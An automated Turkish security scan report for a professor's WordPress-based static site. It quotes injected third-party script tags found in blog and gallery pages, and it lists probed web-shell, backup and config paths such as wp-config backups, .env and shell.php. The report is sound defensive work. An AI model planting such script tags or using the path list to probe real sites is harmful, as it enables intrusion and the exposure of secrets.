# Virüs ve zararlı kod taraması: mcpasayigit/Sk@main

- Tarih: 2026-12-04 10:39 UTC · süre: 91 sn · tarayıcı sürümü 1.0
- Taranan: 2487 dosya, 1061.0 MB · kaynak: dal main, commit 35ed866
- Alan adı: suleymankaynak.com · çevrimiçi kontroller: açık
- **Özet: yüksek 28 · orta 5 · düşük 2 · bilgi 1**
- ClamAV: 2485 dosya tarandı, **bulaşık: 0** (ClamAV 1.5.4/28201/Fri Dec  4 06:28:40 2026, 3628216 imza)

Bu rapor otomatik taramadır; her bulgu zararlı demek değildir. Her bulgunun yanında kanıt satırı vardır.

## Yüksek (28)

### Bu projede daha önce bulunan yabancı script adresi: line.storerightdesicion.com
- Kural: `BILINEN_ALAN` · dosya: 2 · adet: 2
- Sayfaya sonradan eklenmiş yabancı script; ziyaretçinin tarayıcısı bu adresten kod yükler.
- Kanıt: `satır 491: <script src="https://line.storerightdesicion.com/ping/?str.js">`
- Örnek dosyalar: `blog/index.html`, `gallery/index.html`

### Bu projede daha önce bulunan yabancı script adresi: refer.specialadves.com
- Kural: `BILINEN_ALAN` · dosya: 2 · adet: 9
- Sayfaya sonradan eklenmiş yabancı script; ziyaretçinin tarayıcısı bu adresten kod yükler.
- Kanıt: `satır 491: <script src="https://refer.specialadves.com/stack.js?ver=12.3.4">`
- Örnek dosyalar: `blog/index.html`, `gallery/index.html`

### Sayfada daha önce bulunan yabancı alan adı geçiyor: specialadves.com
- Kural: `BILINEN_ALAN_METIN` · dosya: 2 · adet: 2
- Kanıt: `on.com/ping/?str.js' type='text/javascript'></script><script src="https://refer.specialadves.com/stack.js?ver=12.3.4"></script><script src="https://refer.specia`
- Örnek dosyalar: `blog/index.html`, `gallery/index.html`

### Sayfada daha önce bulunan yabancı alan adı geçiyor: storerightdesicion.com
- Kural: `BILINEN_ALAN_METIN` · dosya: 2 · adet: 2
- Kanıt: `"> <div class="wpb_text_column"> <p><script src='https://line.storerightdesicion.com/ping/?str.js' type='text/javascript'></script><script src`
- Örnek dosyalar: `blog/index.html`, `gallery/index.html`

### Canlı sitede yedek/yapılandırma dosyası açık: /.env
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /.git/HEAD
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /.git/config
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /.htaccess
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /.svn/entries
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /backup.sql
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /backup.zip
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /database.sql
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /db.sql
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /error_log
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /info.php
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /phpinfo.php
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /public_html.zip
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /site.zip
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /test.php
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /wp-config.php
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /wp-config.php.bak
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /wp-config.php.old
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /wp-config.php~
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /wp-content/debug.log
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede yedek/yapılandırma dosyası açık: /www.zip
- Kural: `CANLI_GIZLI` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede şüpheli dosya yanıt veriyor: /cgi-bin/shell.php
- Kural: `CANLI_SHELL` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede şüpheli dosya yanıt veriyor: /wp-content/plugins/shell.php
- Kural: `CANLI_SHELL` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Canlı sitede şüpheli dosya yanıt veriyor: /wp-includes/shell.php
- Kural: `CANLI_SHELL` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

## Orta (5)

### Statik sitede WordPress/PHP uç noktası yanıt veriyor: /license.txt
- Kural: `CANLI_WP` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Statik sitede WordPress/PHP uç noktası yanıt veriyor: /readme.html
- Kural: `CANLI_WP` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Statik sitede WordPress/PHP uç noktası yanıt veriyor: /wp-admin/admin-ajax.php
- Kural: `CANLI_WP` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Statik sitede WordPress/PHP uç noktası yanıt veriyor: /wp-login.php
- Kural: `CANLI_WP` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

### Statik sitede WordPress/PHP uç noktası yanıt veriyor: /xmlrpc.php
- Kural: `CANLI_WP` · dosya: 0 · adet: 1
- Kanıt: `HTTP 200 text/html`

## Düşük (2)

### Boş kategori/etiket arşiv sayfaları (yazısı olmayan; 148 sayfa, 0 tanesinde spam/yabancı yazı)
- Kural: `BOS_ARSIV` · dosya: 148 · adet: 148
- Zararsız görünüyor (tema örnek etiketleri vb.); istenirse silinebilir.
- Kanıt: `başlık: Genel – PROF.DR. SÜLEYMAN KAYNAK`
- Örnek dosyalar: `category/genel-en/index.html`, `category/uncategorized-tr/index.html`, `category/yazilar/index.html`, `tag/a1/index.html`, `tag/a2/index.html`, `tag/abilities/index.html`, `tag/academic/index.html`, `tag/accounting/index.html`, `tag/adobe-photoshop/index.html`, `tag/advanced/index.html` …

### Az sayfada (en çok 3) geçen yabancı bağlantılar: 21 alan adı (gözden geçirin)
- Kural: `NADIR_LINK` · dosya: 5 · adet: 52
- Çoğu haber/kaynak göstergesi gibi meşru olabilir; tanımadığınız bir alan adı varsa bakın.
- Kanıt: `apps.webofknowledge.com, books.google.com.tr, insanhaber.com, optisyeninsesi.com, saglik.bugun.com.tr, sozcu.com.tr, t24.com.tr, www.bausch.com.tr, www.cnnturk.com, www.gozkusurlari.com, www.haberekspres.com.tr, www.haberler.com, www.haberturk.com, www.hurriye…`
- Örnek dosyalar: `atif-listesi/index.html`, `basindan-secmeler/index.html`, `press/index.html`, `miyopi-2/index.html`, `miyopi/index.html`

## Bilgi (1)

### Boş dosya
- Kural: `BOS_DOSYA` · dosya: 2 · adet: 2
- Örnek dosyalar: `.nojekyll`, `wp-content/plugins/responsive-lightbox/font/responsive-lightbox.svg`

## WordPress dosya bütünlüğü (wordpress.org resmi sağlama toplamlarıyla)

| Bileşen | Sürüm | Karşılaştırılan | Eşleşen | Farklı | Not |
|---|---|---|---|---|---|
| WordPress çekirdeği | 7.0.8 | 7 | 7 | 0 |  |
| eklenti: contact-form-7 | 6.1.7 | 3 | 3 | 0 |  |
| eklenti: foobox-image-lightbox | 2.8.7 | 2 | 2 | 0 |  |
| eklenti: gallery-by-supsystic | 1.23.1 | 2 | 2 | 0 |  |
| eklenti: instagram-feed | 6.11.4 | 2 | 2 | 0 |  |
| eklenti: jquery-migrate-helper-trunk | 1.12.4-wp,1.4.1-wp |  |  |  | wordpress.org'da bulunamadı (ticari/özel eklenti): dosyalar yalnızca gizleme taramasından geçti |
| eklenti: js_composer | 5.0.1 |  |  |  | wordpress.org'da bulunamadı (ticari/özel eklenti): dosyalar yalnızca gizleme taramasından geçti |
| eklenti: lightview-plus | 3.1.3 |  |  |  | wordpress.org'da bulunamadı (ticari/özel eklenti): dosyalar yalnızca gizleme taramasından geçti |
| eklenti: nextgen-gallery | 4.2.4 | 27 | 27 | 0 |  |
| eklenti: responsive-lightbox | 2.7.8 | 16 | 16 | 0 |  |
| eklenti: revslider | 6.7.20 |  |  |  | wordpress.org'da bulunamadı (ticari/özel eklenti): dosyalar yalnızca gizleme taramasından geçti |
| tema: profkaynak | 1.0.1 |  |  |  | özel/ticari tema: resmi sağlama listesi yok, yalnızca gizleme taramasından geçti |

Doğrulanan (resmi dosyayla birebir aynı) dosya sayısı: 59

- tanı: çekirdek 7.0.8: 3945 kayıt, ilk 2: [('wp-trackback.php', '121b4f8628cbcb748310be3a5d889d6b'), ('xmlrpc.php', 'fb407463c202f1a8ab8783fa5b24ec13')]
- tanı: eklenti contact-form-7 6.1.6: anahtarlar ['plugin', 'version', 'source', 'zip', 'files']; 143 dosya; ilk: [('admin/admin.php', {'md5': '9b85e322e5a4951dfc1fa438baf0c847', 'sha256': 'f22ebc051b0c19fc59e750b9059561e869089208b528f0be3a18aa718f56fdee'})]
- tanı: eklenti foobox-image-lightbox 2.8.4: anahtarlar ['plugin', 'version', 'source', 'zip', 'files']; 261 dosya; ilk: [('assets/css/foobox-block-editor.css', {'md5': '9f301343afdeed4988e040c5dc1106d0', 'sha256': '09c1dade2845403e880cf8d4e9a863166c92d75725cf9ea489e3f473820ee430'…
- tanı: eklenti gallery-by-supsystic 1.17.1: anahtarlar ['plugin', 'version', 'source', 'zip', 'files']; 771 dosya; ilk: [('app/SupsysticGallery.php', {'md5': '447e10f1636487d1daeb84e47f48359c', 'sha256': '147a9e451a0e604cdec1e1ee30a7f23a430ca85de57f4266e675655f974335f3'})]
- tanı: eklenti instagram-feed 6.11.4: anahtarlar ['plugin', 'version', 'source', 'zip', 'files']; 717 dosya; ilk: [('README.txt', {'md5': 'eea82904936e2dcbc0474f609c06fd9d', 'sha256': 'ca1428e6b1cebf05851087855c94ac7845e2438cf942f3672bfbc1ca2b9456d5'})]
- tanı: eklenti nextgen-gallery 4.2.4: anahtarlar ['plugin', 'version', 'source', 'zip', 'files']; 1511 dosya; ilk: [('adminApp/MakepotPlugin.js', {'md5': '54d8b241d005d9ddcb4f14d79ad502eb', 'sha256': 'ceb3d4ff84dbd7ee6b2b6aa7a4e64ce2b78c2a08ed318ec2360ef57e8ecd3fed'})]

## Dış sunucular (sitenin kendi alan adı dışında)

**script** (3 alan adı)

- `line.storerightdesicion.com`: 2 sayfa
- `refer.specialadves.com`: 2 sayfa
- `maps.googleapis.com`: 2 sayfa (tanınan servis)

**iframe** (2 alan adı)

- `docs.google.com`: 4 sayfa (tanınan servis)
- `www.google.com`: 1 sayfa (tanınan servis)

**stil** (1 alan adı)

- `fonts.googleapis.com`: 192 sayfa (tanınan servis)

**görsel/medya** (1 alan adı)

- `gozsagligi.todnet.org`: 2 sayfa

**bağlantı (a href)** (22 alan adı)

- `apps.webofknowledge.com`: 2 sayfa
- `www.youtube.com`: 2 sayfa (tanınan servis)
- `www.hurriyet.com.tr`: 2 sayfa
- `www.cnnturk.com`: 2 sayfa
- `www.radikal.com.tr`: 2 sayfa
- `www.izmirtabip.org.tr`: 2 sayfa
- `www.haberler.com`: 2 sayfa
- `t24.com.tr`: 2 sayfa
- `www.mynet.com`: 2 sayfa
- `www.haberturk.com`: 2 sayfa
- `www.posta.com.tr`: 2 sayfa
- `optisyeninsesi.com`: 2 sayfa
- `saglik.bugun.com.tr`: 2 sayfa
- `www.ttb.org.tr`: 2 sayfa
- `www.haberekspres.com.tr`: 2 sayfa
- `www.gozkusurlari.com`: 2 sayfa
- `insanhaber.com`: 2 sayfa
- `www.zaman.com.tr`: 2 sayfa
- `sozcu.com.tr`: 2 sayfa
- `books.google.com.tr`: 2 sayfa
- `www.bausch.com.tr`: 2 sayfa
- `www.ncbi.nlm.nih.gov`: 1 sayfa

**JS/CSS/SVG dosyalarında geçen, tanınmayan alan adları** (yorum satırlarındaki lisans/belge adresleri de olabilir)

- `github.com`: 4 dosya, ör. `wp-content/plugins/js_composer/assets/lib/waypoints/waypoints.min.js`
- `www.w3.org`: 3 dosya, ör. `wp-content/plugins/revslider/sr6/assets/js/rbtools.min.js`
- `daneden.me`: 1 dosya, ör. `wp-content/plugins/js_composer/assets/lib/bower/animate-css/animate.min.css`
- `opensource.org`: 1 dosya, ör. `wp-content/plugins/js_composer/assets/lib/bower/animate-css/animate.min.css`
- `fontawesome.io`: 1 dosya, ör. `wp-content/plugins/js_composer/assets/lib/bower/font-awesome/css/font-awesome.min.css`
- `una.im`: 1 dosya, ör. `wp-content/plugins/revslider/sr6/assets/css/rs6.css`
- `labs.rampinteractive.co.uk`: 1 dosya, ör. `wp-content/plugins/revslider/sr6/assets/js/rbtools.min.js`
- `www.github.com`: 1 dosya, ör. `wp-content/plugins/revslider/sr6/assets/js/rbtools.min.js`
- `greensock.com`: 1 dosya, ör. `wp-content/plugins/revslider/sr6/assets/js/rbtools.min.js`
- `www.themepunch.com`: 1 dosya, ör. `wp-content/plugins/revslider/sr6/assets/js/rs6.min.js`
- `gist.github.com`: 1 dosya, ör. `wp-content/themes/profkaynak/assets/css/bootstrap.min.css`
- `getbootstrap.com`: 1 dosya, ör. `wp-content/themes/profkaynak/assets/css/bootstrap.min.css`
- `bit.ly`: 1 dosya, ör. `wp-content/themes/profkaynak/assets/js/all.min.js`
- `errors.angularjs.org`: 1 dosya, ör. `wp-content/themes/profkaynak/assets/js/all.min.js`
- `fullcalendar.io`: 1 dosya, ör. `wp-content/themes/profkaynak/style.css`
- `twitter.github.com`: 1 dosya, ör. `wp-content/themes/profkaynak/style.css`
- `runathemes.com`: 1 dosya, ör. `wp-content/themes/profkaynak/style.css`
- `demo.runathemes.com`: 1 dosya, ör. `wp-content/themes/profkaynak/style.css`
- `www.gnu.org`: 1 dosya, ör. `wp-content/themes/profkaynak/style.css`

## Canlı site ve dış kontroller

- Yaygın web shell/yedek/yapılandırma yolları yoklandı (49 yol): yanıt dağılımı {404: 8, 403: 4, 200: 37}
  - `/wp-content/plugins/shell.php` → HTTP 200 text/html 
  - `/wp-includes/shell.php` → HTTP 200 text/html 
  - `/cgi-bin/shell.php` → HTTP 200 text/html 
  - `/wp-config.php` → HTTP 200 text/html 
  - `/wp-config.php.bak` → HTTP 200 text/html 
  - `/wp-config.php.old` → HTTP 200 text/html 
  - `/wp-config.php~` → HTTP 200 text/html 
  - `/.env` → HTTP 200 text/html 
  - `/.git/config` → HTTP 200 text/html 
  - `/.git/HEAD` → HTTP 200 text/html 
  - `/.svn/entries` → HTTP 200 text/html 
  - `/.htaccess` → HTTP 200 text/html 
  - `/backup.zip` → HTTP 200 text/html 
  - `/backup.sql` → HTTP 200 text/html 
  - `/database.sql` → HTTP 200 text/html 
  - `/db.sql` → HTTP 200 text/html 
  - `/site.zip` → HTTP 200 text/html 
  - `/www.zip` → HTTP 200 text/html 
  - `/public_html.zip` → HTTP 200 text/html 
  - `/wp-content/debug.log` → HTTP 200 text/html 
  - `/error_log` → HTTP 200 text/html 
  - `/phpinfo.php` → HTTP 200 text/html 
  - `/info.php` → HTTP 200 text/html 
  - `/test.php` → HTTP 200 text/html 
  - `/wp-login.php` → HTTP 200 text/html 
  - `/xmlrpc.php` → HTTP 200 text/html 
  - `/wp-admin/` → HTTP 200 text/html 
  - `/wp-json/` → HTTP 200 text/html 
  - `/wp-admin/admin-ajax.php` → HTTP 200 text/html 
  - `/readme.html` → HTTP 200 text/html 
  - `/license.txt` → HTTP 200 text/html 
  - `/wp-content/` → HTTP 200 text/html 
  - `/wp-content/uploads/` → HTTP 200 text/html 
  - `/wp-includes/` → HTTP 200 text/html 
  - `/robots.txt` → HTTP 200 text/html 
  - `/sitemap.xml` → HTTP 200 text/html 
  - `/ads.txt` → HTTP 200 text/html 
- Sucuri SiteCheck: `{"http": 200, "warnings": {"site_issue": [{"msg": "403 Forbidden", "type": "Site issue", "info_url": "https://labs.sucuri.net/signatures/sitecheck/warning-400/?403", "location": "https://suleymankaynak.com/basindan-secmeler/"}, {"msg": "403 Forbidden", "type": "Site issue", "info_url": "https://labs.sucuri.net/signatures/sitecheck/warning-400/?403", "location": "https://suleymankaynak.com/curriculum-vitae/"}, {"msg": "404 Not Found", "type": "Site issue", "info_url": "https://labs.sucuri.net/signatures/sitecheck/warning-400/?404", "location": "https://suleymankaynak.com/wp-content/plugins/lightview-plus/js/lightview/lightview.js?ver=3.1.3"}, {"msg": "404 Not Found", "type": "Site issue", "in…`
- Bulunan yabancı script adresi yoklaması: `{"url": "https://line.storerightdesicion.com/ping/?str.js", "alan": "line.storerightdesicion.com", "dns": "çözümlenemiyor ([Errno -2] Name or service not known)"}`
- Bulunan yabancı script adresi yoklaması: `{"url": "https://refer.specialadves.com/stack.js?ver=12.3.4", "alan": "refer.specialadves.com", "dns": ["103.224.212.212"], "http": 404, "tip": "", "bayt": 236, "sha256": "9448f8a1159c9b14e3e1b9d8eab1a6ddf88d26e1f888a34cef430c756e4e6e1e", "skor": 0, "isaretler": [], "yonlendirme": "", "ozellikler": []}`

## Dosya türleri

jpg: 2007, html: 192, jpeg: 78, png: 77, js: 30, css: 28, pdf: 17, ttf: 10, svg: 8, woff: 8, eot: 7, woff2: 6, gif: 6, xml: 5, cur: 2, ico: 2, xsl: 2, nojekyll: 1, txt: 1

